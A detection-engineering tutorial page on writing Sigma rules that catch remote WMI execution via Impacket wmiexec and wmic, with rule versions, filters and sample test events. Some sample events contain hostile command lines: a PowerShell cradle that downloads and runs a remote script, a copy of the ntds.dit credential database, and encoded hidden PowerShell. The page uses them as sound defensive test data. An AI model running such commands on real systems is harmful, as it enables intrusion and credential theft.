# WMI remote execution

> Catch wmiexec and wmic process call create from the parent on the target and the command line on the source.

Source: https://detection.studio/docs/deeper/wmi-execution

If you suspect a command ran remotely through WMI, start with the process tree on the target. The parent can tell you how the command ran even if its arguments look unfamiliar.

> [!TIP] Page summary
> - Alert on a shell whose parent is `WmiPrvSE.exe`, matched with `endswith` so both the 64-bit and 32-bit provider hosts count.
> - Alert on `wmic` with `/node:` and `call create`, with `windash` on the switch.
> - Exclude your management agent by its service account and script path in a [filter file](https://detection.studio/docs/filtering).

## Logs to collect

| Log | Written when | Setting |
| --- | --- | --- |
| [Windows process creation](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon#event-id-1-process-creation) | A new process starts, logged as Sysmon event 1, Security event 4688 or both | [Sysmon](https://detection.studio/docs/sources/windows-endpoint) event 1, an EDR sensor, or Security 4688 with [command lines on](https://detection.studio/docs/sources/windows#audit-policy). 4688 has no `OriginalFileName`. |

## Events on each side

Remote WMI execution starts the new process on the target as a child of the WMI provider host, `WmiPrvSE.exe`. It runs under the caller's logon. Starting it takes one call to `Win32_Process.Create` over DCOM. Impacket's `wmiexec.py` builds on that by wrapping every command in `cmd.exe` and writing the output to a file on `ADMIN$`. It reads the file back over SMB, so you'll find evidence on both machines. [T1047](https://attack.mitre.org/techniques/T1047/) covers both sides.

| Host | Process | Command line |
| --- | --- | --- |
| Target | `cmd.exe`, parent `WmiPrvSE.exe` | `cmd.exe /Q /c whoami 1> \\127.0.0.1\ADMIN$\__1567439113.54 2>&1` |
| Target | `powershell.exe`, parent `WmiPrvSE.exe` | whatever the operator passed to `process call create` |
| Source | `wmic.exe` | `wmic /node:192.0.2.25 process call create "cmd.exe /c ..."` |

Start your rule at the parent. An operator who avoids `WmiPrvSE.exe` has stopped using WMI. A fork of `wmiexec` can change any part of the command line in the table, with its `/Q`, `/c`, loopback `ADMIN$` path and file name made of two underscores and a Unix timestamp. That line is copied from the comments in SigmaHQ's [Impacket lateral movement rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_hktl_impacket_lateral_movement.yml).

## Common rule failures

The first version below matches the parent by its full 64-bit path and writes the `wmic` switch with a slash only.

```sigma live exercise focus="5-17"
title: Remote WMI process creation
logsource:
  product: windows
  category: process_creation
detection:
  selection_target:
    ParentImage: 'C:\Windows\System32\wbem\WmiPrvSE.exe'
    Image|endswith:
      - '\cmd.exe'
      - '\powershell.exe'
  selection_source:
    Image|endswith: '\WMIC.exe'
    CommandLine|contains|all:
      - '/node:'
      - 'call create'
  condition: 1 of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker runs whoami through Impacket wmiexec", "ParentImage": "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /Q /c whoami 1> \\\\127.0.0.1\\ADMIN$\\__1734523811.27 2>&1", "User": "CONTOSO\\jsmith"},
  {"_expect": true, "_note": "An attacker's command reaches the target through the 32-bit WMI provider host", "ParentImage": "C:\\Windows\\SysWOW64\\wbem\\WmiPrvSE.exe", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /Q /c net group \"domain admins\" /domain 1> \\\\127.0.0.1\\ADMIN$\\__1734523840.91 2>&1", "User": "CONTOSO\\jsmith"},
  {"_expect": true, "_note": "An attacker starts a process on a file server with wmic and a hyphen switch", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\wbem\\WMIC.exe", "CommandLine": "wmic -node:192.0.2.25 process call create \"powershell.exe -nop -w hidden -enc SQBFAFgA\"", "User": "CONTOSO\\jsmith"},
  {"_expect": true, "_note": "An attacker starts a process on a file server with wmic and a slash switch", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\wbem\\WMIC.exe", "CommandLine": "wmic /node:192.0.2.25 process call create \"cmd.exe /c copy \\\\192.0.2.25\\c$\\Windows\\NTDS\\ntds.dit C:\\Users\\Public\\\"", "User": "CONTOSO\\jsmith"},
  {"_expect": false, "_note": "A helpdesk engineer lists installed software on a remote laptop with wmic", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\wbem\\WMIC.exe", "CommandLine": "wmic /node:192.0.2.40 product get name,version", "User": "CONTOSO\\helpdesk1"}
]
```

The full path misses the SysWOW64 parent, and the slash-only switch misses the hyphen. Before reading on, try to fix both with two modifiers.

## Two modifiers

`ParentImage|endswith` covers both provider hosts. `windash` expands `-node:` into the hyphen, slash and three Unicode dash forms, as on the [windash page](https://detection.studio/docs/deeper/windash). The rule adds `pwsh.exe` and `OriginalFileName` for renamed copies of `wmic`, and keeps SigmaHQ's [localhost exclusion](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_wmic_remote_execution.yml).

```sigma live focus="7-28"
title: Remote WMI process creation
id: 9c4a7e21-5d8b-4f36-b2a0-1e7f3c9d6a58
logsource:
  product: windows
  category: process_creation
detection:
  selection_target_parent:
    ParentImage|endswith: '\WmiPrvSE.exe'
  selection_target_child:
    Image|endswith:
      - '\cmd.exe'
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_source_img:
    - Image|endswith: '\WMIC.exe'
    - OriginalFileName: 'wmic.exe'
  selection_source_node:
    CommandLine|windash|contains: '-node:'
  selection_source_create:
    CommandLine|contains: 'call create'
  filter_main_localhost:
    CommandLine|contains:
      - 'localhost'
      - '127.0.0.1'
  condition: >
    all of selection_target_* or
    (all of selection_source_* and not filter_main_localhost)
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker runs whoami through Impacket wmiexec", "ParentImage": "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /Q /c whoami 1> \\\\127.0.0.1\\ADMIN$\\__1734523811.27 2>&1", "User": "CONTOSO\\jsmith"},
  {"_expect": true, "_note": "An attacker's command reaches the target through the 32-bit WMI provider host", "ParentImage": "C:\\Windows\\SysWOW64\\wbem\\WmiPrvSE.exe", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /Q /c net group \"domain admins\" /domain 1> \\\\127.0.0.1\\ADMIN$\\__1734523840.91 2>&1", "User": "CONTOSO\\jsmith"},
  {"_expect": true, "_note": "An attacker starts a process on a file server with wmic and a hyphen switch", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\wbem\\WMIC.exe", "CommandLine": "wmic -node:192.0.2.25 process call create \"powershell.exe -nop -w hidden -enc SQBFAFgA\"", "User": "CONTOSO\\jsmith"},
  {"_expect": true, "_note": "An attacker starts a process on a file server with wmic and a slash switch", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\wbem\\WMIC.exe", "CommandLine": "wmic /node:192.0.2.25 process call create \"cmd.exe /c copy \\\\192.0.2.25\\c$\\Windows\\NTDS\\ntds.dit C:\\Users\\Public\\\"", "User": "CONTOSO\\jsmith"},
  {"_expect": false, "_note": "A helpdesk engineer lists installed software on a remote laptop with wmic", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\wbem\\WMIC.exe", "CommandLine": "wmic /node:192.0.2.40 product get name,version", "User": "CONTOSO\\helpdesk1"},
  {"_expect": false, "_note": "The Contoso inventory agent runs its collection script on a workstation over WMI", "ParentImage": "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "powershell.exe -NoProfile -ExecutionPolicy Bypass -File \"C:\\Program Files\\Contoso\\Inventory\\collect.ps1\"", "User": "CONTOSO\\svc_inventory"},
  {"_expect": true, "_note": "An attacker who stole the inventory account runs a download cradle through WMI", "ParentImage": "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "powershell.exe -nop -c iex(iwr http://203.0.113.7/a.ps1)", "User": "CONTOSO\\svc_inventory"}
]
```
```yaml filter focus="8-11"
title: Contoso inventory agent over WMI
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 9c4a7e21-5d8b-4f36-b2a0-1e7f3c9d6a58 # Remote WMI process creation
  selection:
    User: 'CONTOSO\svc_inventory'
    CommandLine|endswith: '-File "C:\Program Files\Contoso\Inventory\collect.ps1"'
  condition: not selection
```

For your management agent, put the service account and the exact script together in a filter. A different command should still trigger an alert even if someone runs it with the stolen account.

## Severity and deployment

Deploy the target-side half on every Windows host and the `wmic` half wherever you have process telemetry on admin workstations. Microsoft has deprecated `wmic`, so expect the source side to move to PowerShell's `Invoke-CimMethod`. This rule doesn't see that. The target side catches both, so treat it as the main rule.

Run SigmaHQ's broad [WmiPrvSE child rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_wmiprvse_spawning_process.yml) as a hunting query, with the shell-only rule above as your alert. The broad rule matches any child and drops processes running as SYSTEM (`LogonId` `0x3e7`), because local WMI event consumers run as SYSTEM and a remote caller runs as itself.

- [Remote service creation](https://detection.studio/docs/deeper/remote-services): The service-based route.

An operator who wants WMI to run their payload again after a reboot creates a permanent [event subscription](https://detection.studio/docs/deeper/wmi-subscriptions). A `Win32_Process` call runs once. A macro that launches through WMI also gets `WmiPrvSE.exe` as the parent instead of Word or Excel, as [Office child processes](https://detection.studio/docs/deeper/office-child-processes) explains, so this rule catches that route too.

## Hunting tips

Don't key your rule on the output file name. A modified wmiexec can write its output under another one. Mandiant saw UNC3524 run one that wrote to `\\127.0.0.1\ADMIN$\debug\DEBUG.LOG`, which no rule keyed on Impacket's double-underscore files matches. The redirect itself survived, and Microsoft's hunting query from the Prestige ransomware case keys on it, matching `cmd.exe` under `WmiPrvSE.exe` with ` 1> \\127.0.0.1\`, `/Q `, `/c ` and ` 2>&1` all on one line. You can add those tokens to the shell rule as a second, high-confidence selection.

The attack surface reduction (ASR) rule "Block process creations originating from PSExec and WMI commands" stops these launches. Microsoft advised turning it on after Prestige. Each launch it blocks writes Defender event 1121. SigmaHQ's rule in the table below alerts when its process is `WmiPrvSE.exe`. Hosts without process telemetry still show the call on the wire. Zeek's DCE-RPC log records `IWbemServices` and `ExecMethod`, which SigmaHQ's network rule matches.

Sweep `C:\Windows` for leftover `__<timestamp>` files on hosts that had no process logging. Stock wmiexec deletes its output file after each command, so one that remains means the operator pressed Ctrl+C or the run failed, as [CrowdStrike](https://www.crowdstrike.com/en-us/blog/how-to-detect-and-prevent-impackets-wmiexec/) explains. The name gives you the time of execution.

## Testing the rule

You can test the target half of the rule on one host. It needs no second machine and no remote credentials. A local call through WMI makes `WmiPrvSE.exe` start `cmd.exe`, the same parent and child a remote call leaves on its target. The rule should alert on the command below.

```powershell
$command = @{ CommandLine = 'cmd.exe /c whoami' }
Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments $command
```

[Atomic Red Team](https://detection.studio/docs/detection-as-code/deployment#run-one-atomic-by-hand)'s T1047 tests start `notepad.exe` by default, which the rule ignores.

## Recordings in Labs

| Atomic Red Team test | Rules matched |
| --- | --- |
| [WMI Execute Remote Process](https://detection.studio/labs/replay?test=T1047-6) | 1, up to medium |
| [Create a Process using WMI Query and an Encoded Command](https://detection.studio/labs/replay?test=T1047-7), 0:12 video | 8, up to high |
| [Impacket wmiexec.py](https://detection.studio/labs/replay?test=T1047-11) | 1, up to low |

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Suspicious WmiPrvSE Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_wmiprvse_susp_child_processes.yml) | SigmaHQ/sigma | LOLBins, and `cmd.exe` running script hosts, under the provider host |
| [Wmiexec Default Output File](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/file/file_event/file_event_win_wmiexec_default_filename.yml) | SigmaHQ/sigma | The `__<timestamp>` output file on `ADMIN$`, `C$` or `D$`, missed by renamed forks |
| [PSExec and WMI Process Creations Block](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/windefend/win_defender_asr_psexec_wmi.yml) | SigmaHQ/sigma | Defender event 1121 from the ASR rule blocking a WMI launch |
| [Successful Account Login Via WMI](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/account_management/win_security_susp_wmi_login.yml) | SigmaHQ/sigma | Event 4624 with `WmiPrvSE.exe` as the logon process |
| [Potentially Suspicious DCE-RPC Calls Indicating Remote Execution](https://github.com/SigmaHQ/sigma/blob/master/rules/network/zeek/zeek_dce_rpc_mitre_bzar_execution.yml) | SigmaHQ/sigma | `IWbemServices` `ExecMethod` and service control calls in Zeek's DCE-RPC log |
| [Remote DCOM/WMI Lateral Movement](https://github.com/SigmaHQ/sigma/blob/master/rules/application/rpc_firewall/rpc_firewall_remote_dcom_or_wmi.yml) | SigmaHQ/sigma | Remote DCOM and WMI interface calls logged by RPC Firewall |
| [WMIexec via SMB admin share](https://github.com/mdecrevoisier/SIGMA-detection-rules/blob/main/windows-os/win-os-WMIexec%20via%20SMB%20admin%20share.yaml) | mdecrevoisier/SIGMA-detection-rules | Event 5145 for the `__<timestamp>` file on `ADMIN$`, the share-audit view (experimental) |

## References

- [SigmaHQ: Potential Impacket Lateral Movement Activity](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_hktl_impacket_lateral_movement.yml)
- [SigmaHQ: WmiPrvSE Spawned A Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_wmiprvse_spawning_process.yml)
- [SigmaHQ: WMIC Remote Command Execution](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_wmic_remote_execution.yml)
- [Impacket wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [ATT&CK T1047: Windows Management Instrumentation](https://attack.mitre.org/techniques/T1047/)
- [Microsoft: New Prestige ransomware impacts organizations in Ukraine and Poland](https://www.microsoft.com/en-us/security/blog/2022/10/14/new-prestige-ransomware-impacts-organizations-in-ukraine-and-poland/)
- [Mandiant: UNC3524, Eye Spy on Your Email](https://cloud.google.com/blog/topics/threat-intelligence/unc3524-eye-spy-email)
- [CrowdStrike: How to detect and prevent Impacket's wmiexec](https://www.crowdstrike.com/en-us/blog/how-to-detect-and-prevent-impackets-wmiexec/)
